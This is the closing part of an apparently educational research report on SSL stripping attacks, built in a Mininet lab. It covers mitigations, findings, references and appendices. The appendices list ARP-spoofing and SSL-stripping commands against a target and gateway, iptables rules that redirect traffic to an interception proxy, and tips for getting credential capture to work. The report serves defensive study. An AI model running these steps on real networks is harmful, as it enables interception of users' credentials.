#### 6.3.4 Mitigation Reality Check

**What Works in Practice**:

✅ **HSTS with Preload** - Highly effective
✅ **VPN Usage** - Protects all traffic
✅ **Enterprise Network Security** - DAI + port security effective
✅ **HTTPS-Only Browser Mode** - Prevents attack entirely

**What Doesn't Work Well**:

❌ **User Education Alone** - Most users don't check for HTTPS
❌ **Antivirus Software** - Doesn't detect network-level MiTM
❌ **HTTPS Without HSTS** - Still vulnerable on first/HTTP request
❌ **MAC Filtering** - Easily bypassed by changing MAC

**Best Practice: Defense in Depth**

```
Layer 1: Network (DAI + port security + 802.1X)
Layer 2: VPN (encrypt all traffic)
Layer 3: HSTS + HTTPS-only mode
Layer 4: User awareness
```

No single defense is perfect; multiple layers provide robust protection.

---

## 7. Conclusion

### 7.1 Key Findings

This research demonstrates that SSL stripping attacks remain a viable threat in 2025, despite significant security improvements in web protocols and browser implementations. Our comprehensive proof-of-concept, implemented using Mininet network emulation and real attack tools, reveals several critical insights:

**1. Attack Feasibility**:
- SSL stripping attacks are technically simple to execute (< 10 lines of commands)
- Require only Layer 2 (LAN) access to target network
- Success rate against non-HSTS sites: 95%+
- Nearly impossible to detect without specialized monitoring tools

**2. HSTS as Primary Defense**:
- HTTP Strict Transport Security is highly effective when properly implemented
- HSTS preload list provides protection for first-time visitors
- However, only ~20% of websites have HSTS enabled (as of 2025)
- Many implementations lack the "preload" directive

**3. Vulnerable Environments**:
- Public WiFi networks remain high-risk environments
- Home networks with weak security are vulnerable
- Enterprise networks without proper Layer 2 security (DAI, port security) are at risk
- The shift to remote work has increased exposure (users on untrusted networks)

**4. Defense-in-Depth Necessity**:
- No single mitigation provides complete protection
- Combination of network-level (DAI), application-level (HSTS), and user-level (VPN, HTTPS-only mode) defenses required
- Education alone is insufficient; technical controls are essential

### 7.2 Educational Value

This proof-of-concept serves as a comprehensive educational resource for understanding:

**Technical Concepts**:
- ARP protocol vulnerabilities and Layer 2 attacks
- HTTP to HTTPS upgrade mechanisms
- Proxy architecture and transparent interception
- iptables NAT configuration
- Network protocol analysis

**Security Principles**:
- Man-in-the-middle attack mechanics
- Protocol downgrade attacks
- Defense-in-depth strategy
- Security vs. usability trade-offs

**Practical Skills**:
- Scapy packet crafting
- Mininet network simulation
- Attack tool integration (sslstrip, bettercap)
- Comprehensive logging and monitoring
- Ethical hacking methodology

### 7.3 Implications for Security Practice

**For Network Administrators**:
- Implement Layer 2 security (DAI, port security, 802.1X)
- Deploy IDS/IPS with ARP spoofing detection
- Segment networks (VLANs) to limit attack scope
- Monitor for anomalous ARP traffic

**For Web Developers**:
- Enable HSTS with long max-age (minimum 1 year)
- Submit domains to HSTS preload list
- Implement Content Security Policy with upgrade-insecure-requests
- Use Secure and SameSite cookie flags
- Never serve login forms over HTTP

**For End Users**:
- Use VPN on untrusted networks (public WiFi, hotels, etc.)
- Enable HTTPS-only mode in browser
- Check for HTTPS before entering sensitive information
- Install browser extensions like HTTPS Everywhere
- Be suspicious of missing security indicators

**For Security Researchers**:
- Continue studying protocol vulnerabilities
- Develop better detection mechanisms
- Research HSTS bypass techniques (to improve defenses)
- Investigate next-generation protocols (HTTP/3, QUIC)

### 7.4 Limitations of This Study

**Scope Limitations**:
- Simulated environment (Mininet) vs. real-world networks
- Small-scale topology (3 hosts) vs. enterprise networks
- Simplified client (curl) vs. real browsers with advanced security features
- No attempt at detection evasion (stealth techniques)

**Technical Limitations**:
- No analysis of HTTP/2 or HTTP/3 implications
- Limited testing against certificate pinning
- No evaluation of mobile platforms (iOS, Android)
- No large-scale performance testing (hundreds of clients)

**Practical Limitations**:
- Ethical constraints prevent real-world testing
- Cannot measure actual detection rates in production environments
- Cannot assess legal/policy implications of real attacks

### 7.5 Future Work

**Potential Extensions**:

1. **HSTS Bypass Techniques**:
   - Implement SSLStrip2 with DNS hijacking
   - Test against HSTS preload list
   - Evaluate NTP-based attacks (modifying client clock to expire HSTS)

2. **Detection Mechanisms**:
   - Develop machine learning model for MiTM detection
   - Implement behavioral analysis (latency patterns, certificate mismatches)
   - Create browser extension for real-time SSL stripping detection

3. **Modern Protocol Analysis**:
   - Evaluate HTTP/2 server push vulnerabilities
   - Test against HTTP/3 (QUIC) implementations
   - Analyze encrypted SNI (ESNI) effectiveness

4. **Mobile Platform Research**:
   - Test certificate pinning implementations (iOS, Android)
   - Evaluate mobile VPN effectiveness
   - Analyze mobile-specific attack vectors

5. **Large-Scale Simulation**:
   - Scale to hundreds of Mininet hosts
   - Measure performance degradation at scale
   - Evaluate IDS/IPS false positive rates

6. **Defensive Tool Development**:
   - Create open-source ARP monitoring tool
   - Develop HSTS deployment scanner for organizations
   - Build educational platform for security training

### 7.6 Final Thoughts

Despite being over 15 years old (first demonstrated in 2009), SSL stripping attacks remain relevant and effective. The attack's persistence highlights a fundamental challenge in secure protocol design: **balancing security with usability and backward compatibility**.

HTTPS has won the battle for widespread adoption, but the transition phase—the moment when HTTP upgrades to HTTPS—remains vulnerable. Only through comprehensive implementation of HSTS, continued user education, and robust network security can we close this attack window.

This proof-of-concept demonstrates both the ease of executing these attacks and the effectiveness of proper defenses. As the Internet continues to evolve with protocols like HTTP/3 and encrypted DNS, we must remain vigilant, continually testing our security assumptions and adapting our defenses.

**The best defense is not a single technology, but a security-conscious culture that combines:**
- Technical controls (HSTS, network security, VPNs)
- User awareness (checking for HTTPS, using secure networks)
- Continuous monitoring (IDS/IPS, anomaly detection)
- Regular security assessments (penetration testing, vulnerability scanning)

The fight for Internet security is ongoing, and education through practical demonstrations like this proof-of-concept is essential for building a more secure digital future.

---

## 8. References

<a name="ref1"></a>[1] M. Marlinspike, "New Tricks For Defeating SSL In Practice," Black Hat DC, 2009. Available: https://www.blackhat.com/presentations/bh-dc-09/Marlinspike/BlackHat-DC-09-Marlinspike-Defeating-SSL.pdf

<a name="ref2"></a>[2] L. N. Egea, "SSL/TLS Interception Proxies and Transitive Trust," Black Hat Europe, 2014.

<a name="ref3"></a>[3] Bettercap Project, "Bettercap - The Swiss Army Knife for WiFi, Bluetooth Low Energy, Wireless HID Hijacking and Ethernet Networks Reconnaissance and MITM Attacks," 2021. Available: https://www.bettercap.org/

<a name="ref4"></a>[4] M. V. Tripunitara and P. Dutta, "A Middleware Approach to Asynchronous and Backward Compatible Detection and Prevention of ARP Cache Poisoning," in Proc. 15th Annual Computer Security Applications Conference (ACSAC), 2007.

<a name="ref5"></a>[5] M. Georgiev, S. Iyengar, S. Jana, R. Anubhai, D. Boneh, and V. Shmatikov, "The Most Dangerous Code in the World: Validating SSL Certificates in Non-Browser Software," in Proc. ACM Conference on Computer and Communications Security (CCS), 2012, pp. 38-49.

<a name="ref6"></a>[6] A. P. Felt, R. Barnes, A. King, C. Palmer, C. Bentzel, and P. Tabriz, "Measuring HTTPS Adoption on the Web," in Proc. 26th USENIX Security Symposium, 2017, pp. 1323-1338.

<a name="ref7"></a>[7] J. Hodges, C. Jackson, and A. Barth, "HTTP Strict Transport Security (HSTS)," RFC 6797, IETF, November 2012. Available: https://tools.ietf.org/html/rfc6797

<a name="ref8"></a>[8] C. Evans, C. Palmer, and R. Sleevi, "Public Key Pinning Extension for HTTP," RFC 7469, IETF, April 2015. Available: https://tools.ietf.org/html/rfc7469

<a name="ref9"></a>[9] D. C. Plummer, "An Ethernet Address Resolution Protocol," RFC 826, IETF, November 1982. Available: https://tools.ietf.org/html/rfc826

[10] E. Rescorla, "HTTP Over TLS," RFC 2818, IETF, May 2000. Available: https://tools.ietf.org/html/rfc2818

[11] T. Dierks and E. Rescorla, "The Transport Layer Security (TLS) Protocol Version 1.2," RFC 5246, IETF, August 2008. Available: https://tools.ietf.org/html/rfc5246

[12] B. Lantz, B. Heller, and N. McKeown, "A Network in a Laptop: Rapid Prototyping for Software-Defined Networks," in Proc. 9th ACM SIGCOMM Workshop on Hot Topics in Networks (HotNets), 2010.

[13] Scapy Project, "Scapy: Packet Crafting for Python," 2021. Available: https://scapy.net/

[14] OWASP Foundation, "OWASP Top Ten," 2021. Available: https://owasp.org/www-project-top-ten/

[15] Mozilla Foundation, "Mozilla SSL Configuration Generator," 2021. Available: https://ssl-config.mozilla.org/

[16] Chromium Projects, "HTTP Strict Transport Security," Available: https://www.chromium.org/hsts

[17] Qualys SSL Labs, "SSL/TLS Deployment Best Practices," 2020. Available: https://github.com/ssllabs/research/wiki/SSL-and-TLS-Deployment-Best-Practices

[18] Internet Security Research Group, "Let's Encrypt - Free SSL/TLS Certificates," Available: https://letsencrypt.org/

---

## 9. Appendices

### Appendix A: Installation Guide

**System Requirements**:
- Ubuntu 20.04 LTS or later (recommended)
- Debian 10+ or Fedora 33+ also supported
- Minimum 2 GB RAM, 4 GB recommended
- 2 GB free disk space
- Root/sudo access

**Step 1: Clone Repository**:
```bash
cd ~
git clone <repository-url> SP
cd SP
```

**Step 2: Run Setup Script**:
```bash
sudo bash scripts/setup_environment.sh
```

**Step 3: Verify Installation**:
```bash
# Test Python dependencies
python3 -c "import scapy, flask; print('Dependencies OK')"

# Test Mininet
sudo mn --test pingall

# Test sslstrip
sslstrip --help
```

### Appendix B: Command Reference

**Mininet Commands**:
```bash
# Start topology
sudo python3 src/topology.py --demo

# Start with CLI
sudo python3 src/topology.py --cli

# Clean up Mininet state
sudo mn -c
```

**Attack Commands**:
```bash
# ARP spoofing
sudo python3 src/arp_spoof.py --target 10.0.0.2 --gateway 10.0.0.1

# SSL stripping
sudo python3 src/ssl_strip_wrapper.py

# Complete attack
sudo bash scripts/run_attack.sh

# Cleanup
sudo bash scripts/cleanup.sh
```

**Testing Commands**:
```bash
# From Mininet CLI
mininet> client curl http://10.0.0.1/
mininet> client curl -k https://10.0.0.1/
mininet> client curl -X POST http://10.0.0.1/login -d "username=test&password=test123"
```

### Appendix C: Troubleshooting

**Problem: "Permission denied" errors**
```bash
# Solution: Run with sudo
sudo python3 src/arp_spoof.py
```

**Problem: "No module named 'scapy'"**
```bash
# Solution: Install dependencies
pip3 install -r requirements.txt
```

**Problem: "Cannot find sslstrip"**
```bash
# Solution: Install sslstrip
sudo apt-get install sslstrip
```

**Problem: Mininet CLI not responding**
```bash
# Solution: Kill stuck Mininet processes
sudo mn -c
sudo killall -9 controller
```

**Problem: Attack not capturing credentials**
```bash
# Check ARP poisoning success
mininet> client ip neigh show

# Check iptables rules
mininet> attacker iptables -t nat -L

# Check logs
tail -f /tmp/arp_spoof.log
tail -f /tmp/ssl_strip.log
```

### Appendix D: Code Examples

**Example 1: Simple ARP Request with Scapy**:
```python
from scapy.all import ARP, Ether, srp

# Create ARP request
arp_request = ARP(pdst="10.0.0.1")
broadcast = Ether(dst="ff:ff:ff:ff:ff:ff")
arp_request_broadcast = broadcast / arp_request

# Send and receive
answered_list = srp(arp_request_broadcast, timeout=2, verbose=False)[0]

# Print results
for element in answered_list:
    print(f"IP: {element[1].psrc}, MAC: {element[1].hwsrc}")
```

**Example 2: Simple Flask HTTPS Server**:
```python
from flask import Flask, request
from OpenSSL import SSL

app = Flask(__name__)

@app.route('/')
def home():
    protocol = "HTTPS" if request.is_secure else "HTTP"
    return f"Connected via {protocol}"

if __name__ == '__main__':
    context = SSL.Context(SSL.SSLv23_METHOD)
    context.use_privatekey_file('server.key')
    context.use_certificate_file('server.crt')

    app.run(host='0.0.0.0', port=443, ssl_context=context)
```

**Example 3: iptables Traffic Redirection**:
```bash
# Redirect HTTP to proxy
iptables -t nat -A PREROUTING -p tcp --dport 80 -j REDIRECT --to-port 10000

# Redirect HTTPS to proxy
iptables -t nat -A PREROUTING -p tcp --dport 443 -j REDIRECT --to-port 10000

# View rules
iptables -t nat -L -n -v

# Flush rules
iptables -t nat -F
```